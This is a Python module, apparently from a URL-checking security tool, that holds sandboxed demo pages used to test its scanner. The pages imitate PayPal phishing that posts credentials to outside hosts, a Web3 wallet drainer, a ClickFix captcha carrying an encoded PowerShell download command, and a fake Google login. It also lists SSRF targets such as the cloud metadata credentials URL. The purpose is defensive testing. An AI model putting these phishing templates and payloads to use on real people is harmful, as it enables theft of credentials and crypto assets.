from __future__ import annotations

from typing import Optional

from backend.models import DemoScenario

# =====================================================================
# Встроенные безопасные демо-страницы (/demo/*)
# =====================================================================

DEMO_PAGES: dict[str, str] = {
    "/demo/phishing-telegram": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>PayPal Security Center — Подтверждение аккаунта</title>
</head>
<body oncontextmenu="return false">
  <h2>PayPal Account Verification</h2>
  <p>Ваш аккаунт временно ограничен. Введите пароль и секретную фразу восстановления (12 words seed phrase):</p>
  <form action="http://198.51.100.42/collect.php" method="POST">
    <input type="email" name="email" placeholder="Email">
    <input type="password" name="password" placeholder="Пароль от аккаунта">
    <textarea name="recovery_phrase" placeholder="Введите 12 words recovery phrase"></textarea>
    <button type="submit">Подтвердить</button>
  </form>
  <iframe src="https://evil-exploit-kit.xyz/silent-loader.html" width="0" height="0" style="display:none;"></iframe>
  <script>
    const DEMO_TG_ENDPOINT = "https://api.tele" + "gram.org/bot691234567:AAH_DemoFakeTokenForScannerTest99/sendMessage";
    console.log("Demo simulation loaded:", DEMO_TG_ENDPOINT);
  </script>
</body>
</html>""",
    "/demo/crypto-drainer": """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Uniswap V4 Exclusive Token Claim</title>
</head>
<body>
  <h1>Claim Your $UNI Governance Reward</h1>
  <button id="claimBtn">Connect Wallet & Claim</button>
  <script>
    var _0x4f2a = ['\\x65\\x74\\x68\\x5f\\x73\\x69\\x67\\x6e', 'setApprovalForAll', 'PermitSingle', '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff', 'request'];
    async function simulateDrainerPreview() {
      if (window["ethereum"]) {
        const allowance = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";
        const payload = {
          method: "eth_" + "sign",
          contractCall: "setApprovalForAll(0x000000000022D473030F116dDEE9F6B43aC78BA3, true)",
          typedData: "signTypedData_v4 -> PermitSingle"
        };
        console.log("Simulated drainer structure (not executed):", allowance, payload);
      }
    }
  </script>
</body>
</html>""",
    "/demo/clickfix-captcha": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>Cloudflare Security Check — Verify You Are Human</title>
</head>
<body>
  <div class="captcha-box">
    <h2>Подтвердите, что вы не робот</h2>
    <p>Нажмите клавиши <b>Win + R</b>, затем <b>Ctrl + V</b> и <b>Enter</b> для завершения проверки браузера.</p>
  </div>
  <script>
    function prepareFakeVerificationCommand() {
      const cmd = "powershell.exe -w hidden -NoProfile -EncodedCommand SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vZGVtby5sb2NhbCcp";
      if (false) {
        navigator.clipboard.writeText(cmd);
        document.execCommand('copy');
      }
    }
  </script>
</body>
</html>""",
    "/demo/bitb-oauth": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>Steam Community Gift Card Portal</title>
</head>
<body>
  <div class="fake-browser-window">
    <div class="fake-titlebar">Google — Вход в аккаунт</div>
    <div class="fake-url-bar">🔒 https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn</div>
    <form action="http://untrusted-collector.top/grab" method="POST">
      <input type="password" name="google_pass" placeholder="Введите пароль Google">
    </form>
  </div>
  <script>
    function triggerDemoDriveBy() {
      const encodedHtml = window["at" + "ob"]("PGlucHV0IHR5cGU9InBhc3N3b3JkIiBuYW1lPSJzZWNyZXQiPg==");
      const a = document.createElement('a');
      a.href = "https://cdn-mirror.xyz/CriticalSecurityPatch_v2.exe";
      a.download = "CriticalSecurityPatch_v2.exe";
      document.documentElement.requestFullscreen();
    }
  </script>
</body>
</html>""",
    "/demo/safe-page": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Демо-стенд для проверки ссылок (ПКМ -> URL Checker)</title>
  <style>
    body { font-family: system-ui, -apple-system, sans-serif; max-width: 820px; margin: 40px auto; padding: 0 20px; background: #0f172a; color: #f8fafc; line-height: 1.6; }
    .card { background: #1e293b; border: 1px solid #334155; border-radius: 12px; padding: 20px; margin-bottom: 16px; }
    a { color: #38bdf8; font-weight: 600; text-decoration: none; }
    a:hover { text-decoration: underline; }
    .badge { display: inline-block; padding: 2px 8px; border-radius: 99px; font-size: 12px; font-weight: 700; margin-left: 8px; }
    .crit { background: #7f1d1d; color: #fecaca; }
    .safe { background: #14532d; color: #bbf7d0; }
  </style>
</head>
<body>
  <h1>🛡️ Тестовый полигон ссылок URL Checker</h1>
  <p>Нажмите <b>правой кнопкой мыши (ПКМ)</b> по любой из ссылок ниже и выберите пункт <b>«🔍 Проверить ссылку в URL Checker»</b> из контекстного меню расширения, чтобы увидеть мгновенный вердикт прямо на странице:</p>

  <div class="card">
    <h3>1. Фишинг PayPal с эксфильтрацией в Telegram <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/phishing-telegram">http://127.0.0.1:8000/demo/phishing-telegram</a></p>
  </div>

  <div class="card">
    <h3>2. Web3 Криптодрейнер (Approval + Permit2) <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/crypto-drainer">http://127.0.0.1:8000/demo/crypto-drainer</a></p>
  </div>

  <div class="card">
    <h3>3. ClickFix / Fake Cloudflare Captcha <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/clickfix-captcha">http://127.0.0.1:8000/demo/clickfix-captcha</a></p>
  </div>

  <div class="card">
    <h3>4. Browser-in-the-Browser (BitB) + Автозагрузка <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/bitb-oauth">http://127.0.0.1:8000/demo/bitb-oauth</a></p>
  </div>

  <div class="card">
    <h3>5. SSRF-атака через HTTP 302 редирект на 169.254.169.254 <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/ssrf-redirect">http://127.0.0.1:8000/demo/ssrf-redirect</a></p>
  </div>

  <div class="card">
    <h3>6. Контрольная чистая страница <span class="badge safe">SAFE</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/safe-page">http://127.0.0.1:8000/demo/safe-page</a></p>
  </div>

  <p><a href="/">← Вернуться в главную Веб-панель URL Checker</a></p>
</body>
</html>""",
}

ALLOWED_SSRF_DEMO_TARGETS = {
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://127.0.0.1:8000/api/v1/history",
    "http://0x7f.1/secret",
}

# Изоляция /demo/* в opaque origin (sandbox без allow-scripts и без allow-same-origin):
# страницы демо-стенда физически не могут исполнять JS или обращаться к cookie/API веб-панели на 127.0.0.1:8000
DEMO_SAFE_CSP = (
    "sandbox allow-popups; "
    "default-src 'none'; "
    "style-src 'unsafe-inline'; "
    "frame-ancestors 'none'"
)
DEMO_SANDBOX_CSP = (
    "sandbox; "
    "default-src 'none'; "
    "frame-ancestors 'none'"
)


def resolve_demo_html(path: str) -> Optional[str]:
    return DEMO_PAGES.get(path.rstrip("/") if path != "/" else path)


def get_demo_csp(path: str) -> str:
    clean = path.rstrip("/")
    return DEMO_SAFE_CSP if clean == "/demo/safe-page" else DEMO_SANDBOX_CSP


def get_demo_scenarios_list() -> list[DemoScenario]:
    return [
        DemoScenario(
            id="phishing-telegram",
            title="Фишинг PayPal + Telegram Exfil",
            category="Credential Phishing",
            url="http://127.0.0.1:8000/demo/phishing-telegram",
            description="Имитация бренда PayPal, форма перехвата пароля и seed-фразы, скрытый iframe и эксфильтрация в Telegram (разбитая конкатенацией).",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="crypto-drainer",
            title="Web3 Airdrop Криптодрейнер",
            category="Web3 / Drainer",
            url="http://127.0.0.1:8000/demo/crypto-drainer",
            description="Обфусцированный скрипт (_0x), window['ethereum'], 'eth_'+'sign', setApprovalForAll и Permit2.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="clickfix-captcha",
            title="ClickFix / Fake Cloudflare Captcha",
            category="Pastejacking Exploit",
            url="http://127.0.0.1:8000/demo/clickfix-captcha",
            description="Фейковая проверка 'Verify you are human', тайно копирующая вредоносную команду PowerShell (-EncodedCommand) в буфер обмена.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="bitb-oauth",
            title="BitB OAuth + Drive-by Download",
            category="Browser-in-the-Browser",
            url="http://127.0.0.1:8000/demo/bitb-oauth",
            description="Поддельное окно авторизации Google OAuth внутри DOM, window['at'+'ob'] и автоматическая Drive-by загрузка .exe файла.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="ssrf-redirect",
            title="HTTP 302 SSRF Redirect (169.254.169.254)",
            category="SSRF Redirect Guard",
            url="http://127.0.0.1:8000/demo/ssrf-redirect",
            description="Живая проверка перехвата HTTP 302 редиректа во внутреннюю метадата-сеть 169.254.169.254.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="safe-page",
            title="Контрольная безопасная страница",
            category="Safe Baseline",
            url="http://127.0.0.1:8000/demo/safe-page",
            description="Безопасная тестовая страница со списком ссылок для проверки ПКМ через браузерное расширение.",
            expected_verdict="SAFE",
        ),
    ]
